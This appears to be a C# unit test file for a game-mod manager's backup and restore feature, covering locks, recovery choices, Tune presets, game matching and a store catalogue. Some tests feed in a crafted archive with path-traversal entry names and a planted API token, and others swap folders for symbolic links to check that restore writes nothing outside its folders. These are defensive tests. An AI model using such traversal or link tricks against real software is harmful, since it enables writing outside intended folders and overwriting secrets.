        Assert.Contains("config/tune-presets.json", result.Plan!.RefusedFiles);
        Assert.Contains("FavouriteGames", File.ReadAllText(Data("game-library.json"))); // the rest restored
    }

    [Fact]
    public void S10_TheTuneMerge_WaitsForTunesLock_AndSkipsTheStoreWhenItCantGetIt()
    {
        var (game, _) = SeedPc();
        Put(Config("tune-presets.json"), TuneLedger("Backed up", "steam:1", "/x"));
        var zip = WriteBackup(game);
        var mine = Put(Config("tune-presets.json"), TuneLedger("Mine", "steam:7", "/y"));
        var before = File.ReadAllText(mine);
        using (new FileStream(Path.GetFullPath(mine) + ".lock", FileMode.OpenOrCreate, FileAccess.ReadWrite, FileShare.None)) // a Tune in another window
        {
            var result = new RhiRestore(_folders) { MergeLockWait = TimeSpan.FromMilliseconds(300) }.Apply(zip);
            Assert.True(result.Restored);
            Assert.Equal(before, File.ReadAllText(mine));
            Assert.Contains("config/tune-presets.json", result.Plan!.RefusedFiles);
        }
        var again = new RhiRestore(_folders).Apply(zip);
        Assert.DoesNotContain("config/tune-presets.json", again.Plan!.RefusedFiles);
        Assert.Contains("Backed up", File.ReadAllText(mine));
        Assert.Contains("steam:7", File.ReadAllText(mine)); // this PC's tuned game kept
    }

    // ── Round 3 ────────────────────────────────────────────────────────────────

    private string Outside() => Directory.CreateDirectory(Path.Combine(_root, "outside")).FullName;

    // Swaps an RHI folder for a link to the (empty) outside folder, keeping its content beside it.
    private void LinkOut(string rhiFolder, string outside)
    {
        Directory.Move(rhiFolder, rhiFolder + ".real");
        Directory.CreateSymbolicLink(rhiFolder, outside);
    }

    // S12: the root and every level already there are checked before any folder is made.
    [Fact]
    public void S12_WriteTarget_IntoALinkedRoot_MakesNothingOutside()
    {
        var outside = Outside();
        LinkOut(_folders.Data, outside);

        Assert.Throws<IOException>(() => RhiRestore.WriteTarget(_folders.Data, "Custom/Shaders/mine.fx", "x"u8.ToArray()));

        Assert.Empty(Directory.GetFileSystemEntries(outside));
    }

    [Fact]
    public void S12_WriteTarget_ThroughALinkedLevel_MakesNothingOutside()
    {
        var outside = Outside();
        Directory.CreateSymbolicLink(Path.Combine(_folders.Data, "Custom"), outside);

        Assert.Throws<IOException>(() => RhiRestore.WriteTarget(_folders.Data, "Custom/Shaders/mine.fx", "x"u8.ToArray()));

        Assert.Empty(Directory.GetFileSystemEntries(outside));
    }

    [Fact]
    public void S12_AFreshRestore_WhoseRootTurnsIntoALinkBeforeItsWrites_MakesNothingOutside()
    {
        var (game, _) = SeedPc();
        var zip = WriteBackup(game);
        Directory.Delete(_folders.Data, recursive: true);
        Directory.CreateDirectory(_folders.Data); // a new PC: Custom/Shaders, artwork/custom aren't here
        var outside = Outside();
        var restore = new RhiRestore(_folders) { CommitStepForTesting = i => { if (i == 0) LinkOut(_folders.Data, outside); } };

        Assert.Equal(RestoreProblem.Failed, restore.Apply(zip).Problem);

        Assert.Empty(Directory.GetFileSystemEntries(outside));
    }

    [Fact]
    public void S12_TryAgain_IntoALinkedConfigRoot_MakesNothingOutside()
    {
        var (restore, _, _) = FailedRecovery("unwritable");
        restore.RollbackStepForTesting = null;
        var outside = Outside();
        LinkOut(_folders.Config, outside);

        Assert.Equal(RecoveryOutcome.Failed, restore.TryAgain(restore.InspectRecovery().Version));

        Assert.Empty(Directory.GetFileSystemEntries(outside));
        Assert.True(restore.HasUnfinished);
    }

    // S13: every recovery choice takes the start-up barrier and looks at the record again under it.
    [Fact]
    public async Task S13_TwoWindowsChooseAtOnce_OneActs_TheOtherSeesItsResult_AndNoStartContinuesMeanwhile()
    {
        var (restore, before, _) = FailedRecovery("unwritable");
        var version = restore.InspectRecovery().Version;
        using var inRollback = new ManualResetEventSlim();
        using var release = new ManualResetEventSlim();
        var first = new RhiRestore(_folders) { RollbackStepForTesting = _ => { inRollback.Set(); release.Wait(TimeSpan.FromSeconds(20)); } };
        var second = new RhiRestore(_folders) { RecoveryBarrierWait = TimeSpan.FromSeconds(20) };

        var tryAgain = Task.Run(() => first.TryAgain(version));
        Assert.True(inRollback.Wait(TimeSpan.FromSeconds(20)));
        var keep = Task.Run(() => second.KeepAsNow(version)); // the other window, at the same moment
        using (var start = RestoreStartupBarrier.Enter(_folders.State, TimeSpan.FromMilliseconds(300)))
            Assert.Null(start); // a new start waits: it never reads the stores halfway through the recovery
        await Task.Delay(300);
        Assert.False(keep.IsCompleted); // waits for the barrier
        release.Set();

        Assert.Equal(RecoveryOutcome.Settled, await tryAgain);
        Assert.Equal(RecoveryOutcome.Changed, await keep); // it saw the record had gone, and acted on nothing
        Assert.Equal(RecoveryKind.None, second.InspectRecovery().Kind);
        Assert.Equal(before[Config("settings.json")], File.ReadAllText(Config("settings.json")));
    }

    [Fact]
    public void S13_ARecordThatChangedSinceTheWindowLooked_IsShown_NotActedOn()
    {
        var (restore, _, _) = FailedRecovery("unwritable");
        var looked = restore.InspectRecovery().Version;
        var record = Path.Combine(_folders.State, RhiRestore.RecordName);
        var json = JsonNode.Parse(File.ReadAllText(record))!.AsObject();
        json["Problems"] = new JsonArray("game-library.json: could not be written"); // another window tried again since
        File.WriteAllText(record, json.ToJsonString());

        Assert.Equal(RecoveryOutcome.Changed, restore.KeepAsNow(looked));
        Assert.True(File.Exists(record));
        restore.RollbackStepForTesting = null;
        Assert.Equal(RecoveryOutcome.Changed, restore.TryAgain(looked));
        Assert.Contains("game-library.json: could not be written", restore.InspectRecovery().Problems);
    }

    // S15: Keep things as they are now settles nothing unless the record really went.
    [Fact]
    public void S15_Keep_WithTheStateFolderUnwritable_FailsVisibly_AndTheRecordAndCopiesStay()
    {
        var (restore, _, _) = FailedRecovery("copy-missing");
        var version = restore.InspectRecovery().Version;
        RestoreStartupBarrier.Enter(_folders.State, TimeSpan.FromSeconds(1))!.Dispose(); // the lock file is there, as on any start
        var record = Path.Combine(_folders.State, RhiRestore.RecordName);
        File.SetUnixFileMode(_folders.State, UnixFileMode.UserRead | UnixFileMode.UserExecute);
        try
        {
            Assert.Equal(RecoveryOutcome.Failed, restore.KeepAsNow(version));
        }
        finally { File.SetUnixFileMode(_folders.State, UnixFileMode.UserRead | UnixFileMode.UserWrite | UnixFileMode.UserExecute); }
        Assert.True(File.Exists(record));
        Assert.NotEmpty(Directory.GetDirectories(Path.Combine(_folders.State, RhiRestore.KeepFolderName)));
        Assert.Equal(RecoveryKind.Incomplete, restore.InspectRecovery().Kind);
    }

    // S16: a Tune payload counts only when Tune's own loader takes it.
    [Theory]
    [InlineData("""{"Presets":42,"Games":{}}""")]
    [InlineData("""{"Presets":[],"Games":{"steam:1":7}}""")]
    [InlineData("null")]
    public void S16_ATunePayloadTunesLoaderRefuses_LeavesThisPcsFile_WhichStillLoads(string payload)
    {
        var (game, _) = SeedPc();
        Put(Config("tune-presets.json"), payload);
        var zip = WriteBackup(game);
        var mine = Put(Config("tune-presets.json"), TuneLedger("Mine", "steam:7", Path.Combine(_folders.Data, "tune-backups", "x", "a.dll")));
        var before = File.ReadAllText(mine);

        var result = new RhiRestore(_folders).Apply(zip);

        Assert.True(result.Restored);
        Assert.Equal(before, File.ReadAllText(mine));
        Assert.Contains("config/tune-presets.json", result.Plan!.RefusedFiles);
        var loaded = new RHI.Desktop.Tune.TunePresetFile(mine).Load(out var unreadable);
        Assert.False(unreadable);
        Assert.True(loaded!.Games.ContainsKey("steam:7"));
    }

    [Theory]
    [InlineData("""{"Presets":[],"Games":5}""")]
    [InlineData("""{"Presets":42,"Games":{}}""")] // only the tuned games are taken from here: the check of this file itself catches it
    public void S16_ThisPcsTuneFile_ThatTunesLoaderRefuses_IsLeftAsItIs(string here)
    {
        var (game, _) = SeedPc();
        Put(Config("tune-presets.json"), TuneLedger("Backed up", "steam:1", "/x"));
        var zip = WriteBackup(game);
        var mine = Put(Config("tune-presets.json"), here);

        var result = new RhiRestore(_folders).Apply(zip);

        Assert.Equal(here, File.ReadAllText(mine));
        Assert.Contains("config/tune-presets.json", result.Plan!.RefusedFiles);
    }

    // Mutant: a StoreOf that takes any rhi/ entry writes the planted token and records here.
    [Fact]
    public void Restore_IgnoresEverythingABackupNeverCarries_APlantedTokenInstallRecordOrPathOutside()
    {
        SeedPc();
        var token = File.ReadAllText(Config("github_api.txt"));
        var records = File.ReadAllText(Data("deployments.json"));
        var zip = Path.Combine(_root, "planted.rhibackup");
        using (var archive = ZipFile.Open(zip, ZipArchiveMode.Create))
        {
            void Add(string name, string text)
            {
                using var w = new StreamWriter(archive.CreateEntry(name).Open());
                w.Write(text);
            }
            Add(BackupArchive.ManifestEntry, JsonSerializer.Serialize(new BackupManifest { Games = [new BackupGame { Name = "G", ConfigFolder = "games/0", ConfigFiles = ["dxgi.dll"] }] }));
            Add("rhi/config/github_api.txt", "ghp_planted");
            Add("rhi/data/deployments.json", """{"records":[{"planted":true}]}""");
            Add("rhi/data/../../escaped.json", "{}");
            Add("rhi/data/Custom/../../escaped2.json", "{}"); // data/Custom/../.. is the test's root
            Add("games/0/dxgi.dll", "MZ");
            Add("games/0/../../x.ini", "x");
            Add("rhi/config/settings.json", """{"ReShadeChannel":"Nightly"}""");
        }

        var result = new RhiRestore(_folders).Apply(zip);

        Assert.True(result.Restored);
        Assert.Equal(token, File.ReadAllText(Config("github_api.txt")));
        Assert.Equal(records, File.ReadAllText(Data("deployments.json")));
        Assert.False(File.Exists(Path.Combine(_root, "escaped.json")));
        Assert.False(File.Exists(Path.Combine(_root, "escaped2.json")));
        Assert.False(File.Exists(Path.Combine(_folders.State, "restore", "games", "0", "dxgi.dll")));
        Assert.Contains("Nightly", File.ReadAllText(Config("settings.json"))); // what a backup does carry is restored
    }

    [Fact]
    public void StagedRestore_IsAppliedOnceAtTheNextStart()
    {
        var (game, _) = SeedPc();
        var zip = WriteBackup(game);
        ChangeEverything();
        var restore = new RhiRestore(_folders);
        Assert.Equal("Lies of P", restore.Stage(zip, 4242).Games.Single().Name);
        Assert.True(restore.HasPending);
        Assert.Equal(4242, restore.PendingProcess);
        Assert.Throws<InvalidDataException>(() => restore.Stage(Put(Path.Combine(_root, "bad.rhibackup"), "x"), 1));

        var applied = new RhiRestore(_folders).ApplyPending();

        Assert.True(applied!.Restored);
        Assert.Contains("Stable", File.ReadAllText(Config("settings.json")));
        Assert.False(restore.HasPending);
        Assert.Null(new RhiRestore(_folders).ApplyPending());
    }

    [Fact]
    public void Review_PutsTheGamesSettingsFilesBack_KeepingTheOnesAlreadyThere()
    {
        var (game, _) = SeedPc();
        var zip = WriteBackup(game);
        var restore = new RhiRestore(_folders);
        Assert.True(restore.Apply(zip).Restored);
        var plan = restore.LoadPlan()!;
        File.Delete(Path.Combine(game, "relimiter.ini"));
        Put(Path.Combine(game, "reshade.ini"), "[GENERAL]\nmine=1");
        var preExisting = RhiRestore.ExistingConfigs(plan.Games[0], game);

        var written = restore.RestoreGameConfigs(plan.Games[0], game, preExisting);

        Assert.Equal("[ReLimiter]\nFps=141", File.ReadAllText(Path.Combine(game, "relimiter.ini")));
        Assert.Equal("[GENERAL]\nmine=1", File.ReadAllText(Path.Combine(game, "reshade.ini"))); // the user's current file is kept
        Assert.Equal(1, written);
        restore.ClearPlan();
        Assert.Null(restore.LoadPlan());
    }

    // ── Tune (#347) ────────────────────────────────────────────────────────────

    private string TuneLedger(string presetName, string tunedGame, string preCopy)
        => System.Text.Json.JsonSerializer.Serialize(new RHI.Desktop.Tune.TuneData
        {
            Presets = [new RHI.Desktop.Tune.TunePreset { Id = "p-" + presetName, Name = presetName }],
            Games = new(StringComparer.OrdinalIgnoreCase)
            {
                [tunedGame] = new RHI.Desktop.Tune.TunedGameState
                {
                    PresetId = "p-" + presetName, PresetName = presetName,
                    Entries = [new RHI.Desktop.Tune.TuneEntry { Id = "dlss", Files = [new RHI.Desktop.Tune.TuneFile { Path = "/games/x/nvngx_dlss.dll", PreCopy = preCopy }] }],
                },
            },
        });

    // A backup never carries Tune's pre-Tune copies, so a tuned game from a backup would send Untune (and Uninstall game)
    // looking for copies that aren't there. The presets come back; the tuned games stay this PC's. Mutant: dropping
    // KeepFromThisPc restores the backup's tuned game and fails both halves.
    [Fact]
    public void Restore_BringsBackTunePresets_ButNeverTheBackupsTunedGames()
    {
        var (game, _) = SeedPc();
        var copies = Path.Combine(_folders.Data, "tune-backups", "abc");
        var preCopy = Put(Path.Combine(copies, "nvngx_dlss.dll"), "MZ the game's own DLSS");
        Put(Config("tune-presets.json"), TuneLedger("Mine", "steam:1", preCopy));
        var zip = WriteBackup(game);
        Assert.DoesNotContain(Entries(zip), e => e.Contains("tune-backups", StringComparison.Ordinal)); // the copies are not in it

        // A new PC: no ledger, no copies.
        File.Delete(Config("tune-presets.json"));
        Directory.Delete(Path.Combine(_folders.Data, "tune-backups"), recursive: true);
        Assert.True(new RhiRestore(_folders).Apply(zip).Restored);
        var restored = new RHI.Desktop.Tune.TunePresetFile(Config("tune-presets.json")).Load(out var unreadable)!;
        Assert.False(unreadable);
        Assert.Equal(["Mine"], restored.Presets.Select(p => p.Name));
        Assert.Empty(restored.Games); // nothing names a copy that isn't here

        // The same PC, tuned differently since the backup: this PC's tuned games (and their copies) stay.
        var now = Put(Path.Combine(_folders.Data, "tune-backups", "def", "nvngx_dlss.dll"), "MZ");
        Put(Config("tune-presets.json"), TuneLedger("Newer", "steam:2", now));
        Assert.True(new RhiRestore(_folders).Apply(zip).Restored);
        restored = new RHI.Desktop.Tune.TunePresetFile(Config("tune-presets.json")).Load(out _)!;
        Assert.Equal(["Mine"], restored.Presets.Select(p => p.Name)); // the backup's presets
        Assert.Equal(["steam:2"], restored.Games.Keys); // this PC's tuned game, not the backup's
        Assert.Equal(now, restored.Games["steam:2"].Entries.Single().Files.Single().PreCopy);
        Assert.True(File.Exists(now));
    }

    [Fact]
    public void Backup_KeepsExtrasSettingsFiles_InTheGameFolder()
    {
        var (game, _) = SeedPc();
        Put(Path.Combine(game, "dlss-enabler.ini"), "[DLSS]");
        Put(Path.Combine(game, "Gyro4All", "gyrolib.ini"), "[gyro]");
        Assert.Contains("dlss-enabler.ini", BackupArchive.FindGameConfigFiles(game));
        Assert.Contains("Gyro4All/gyrolib.ini", BackupArchive.FindGameConfigFiles(game));
    }

    // ── Matching ───────────────────────────────────────────────────────────────

    [Fact]
    public void Matching_ByStoreIdThenNameAndStoreThenAnUnambiguousName_NeverByFolder()
    {
        var backup = new List<BackupGame>
        {
            new() { Name = "Lies of P", Store = "Steam", Key = "steam:1", InstallPath = "/old/a" },
            new() { Name = "Hand Added", Store = "Manual", Key = "folder:manual|/old/hand", InstallPath = "/old/hand" },
            new() { Name = "Bought Twice", Store = "Heroic", Key = "heroic:x", InstallPath = "/old/b" },
            new() { Name = "Ambiguous", Store = "Lutris", Key = "folder:lutris|/old/c" },
            new() { Name = "Gone", Store = "Steam", Key = "steam:9" },
        };
        var current = new List<(string Key, string Name, string Store)>
        {
            ("folder:manual|/new/hand", "Hand Added", "Manual"),
            ("steam:1", "Lies of P (renamed)", "Steam"), // the store's id wins over the name
            ("folder:lutris|/new/b", "Bought Twice", "Lutris"),
            ("steam:5", "Ambiguous", "Steam"), ("heroic:y", "Ambiguous", "Heroic"),
            ("folder:manual|/old/a", "Somewhere", "Manual"), // the old folder, another game: never matched by path
        };

        Assert.Equal([1, 0, 2, -1, -1], BackupMatching.Match(backup, current));
    }

    // ── The store catalogue ────────────────────────────────────────────────────

    private static string RepoRoot()
    {
        var dir = new DirectoryInfo(AppContext.BaseDirectory);
        while (dir is not null && !File.Exists(Path.Combine(dir.FullName, "RHI-Linux.sln"))) dir = dir.Parent;
        return dir?.FullName ?? throw new InvalidOperationException("repository root not found");
    }

    private static readonly Regex StorePath = new(
        @"(?<root>LinuxPaths\.Rhi(?:Config|Data|State)|(?:_?settingsStore|model\.Snapshot|Snapshot|_shell)\.(?:ConfigRoot|DataRoot)|LauncherOptions(?:Config|Data)Root)(?<parts>(?:\s*,\s*""[^""]+"")+)",
        RegexOptions.Compiled);

    /// <summary>
    /// Every store the source builds from RHI's config, data and state folders is in BackupStores, included or excluded with
    /// a reason. A new store (Tune presets, a lane's own file) fails here until it is put in one of the two lists.
    /// </summary>
    [Fact]
    public void Catalogue_ClassifiesEveryStoreTheSourceBuilds()
    {
        var found = new SortedSet<string>(StringComparer.Ordinal);
        foreach (var file in RHI.Core.Services.SafeFileEnumeration.Files(Path.Combine(RepoRoot(), "src"), "*.cs")
                     .Where(f => !f.Contains("/obj/", StringComparison.Ordinal) && !f.Contains("/bin/", StringComparison.Ordinal)))
        {
            foreach (Match match in StorePath.Matches(File.ReadAllText(file)))
            {
                var root = match.Groups["root"].Value switch
                {
                    var r when r.Contains("Config", StringComparison.Ordinal) => "config",
                    var r when r.Contains("State", StringComparison.Ordinal) => "state",
                    _ => "data",
                };
                var parts = Regex.Matches(match.Groups["parts"].Value, @"""([^""]+)""").Select(m => m.Groups[1].Value);
                found.Add(root + "/" + string.Join('/', parts));
            }
        }
        found.Add("state/logs"); // LinuxPaths.LogDirectory
        Assert.True(found.Count > 50, $"the scan found the stores ({found.Count})");
        var unclassified = found.Where(path => !BackupStores.IsClassified(path)).ToList();
        Assert.True(unclassified.Count == 0, "Not in BackupStores.Included or Excluded: " + string.Join(", ", unclassified));
        foreach (var store in BackupStores.Included)
            Assert.DoesNotContain(BackupStores.RootName(store.Root) + "/" + store.Path, BackupStores.Excluded.Keys);
        Assert.All(BackupStores.Excluded, pair => Assert.False(string.IsNullOrWhiteSpace(pair.Value), pair.Key + " needs its reason"));
    }

    [Fact]
    public void Catalogue_NeverCarriesASecretRecordOrCache()
    {
        foreach (var never in new[] { "rhi/config/github_api.txt", "rhi/config/nexus_api.txt", "rhi/config/steamgriddb_api.txt", "rhi/data/deployments.json",
                     "rhi/data/journal/x.json", "rhi/data/instances/1.instance", "rhi/config/backup.json", "rhi/cache/pcgw_data.json" })
            Assert.Null(BackupStores.StoreOf(never));
        Assert.NotNull(BackupStores.StoreOf("rhi/data/Custom/Shaders/x.fx"));
        Assert.Null(BackupStores.StoreOf("rhi/data/Custom")); // a folder entry alone is nothing to write
    }
}
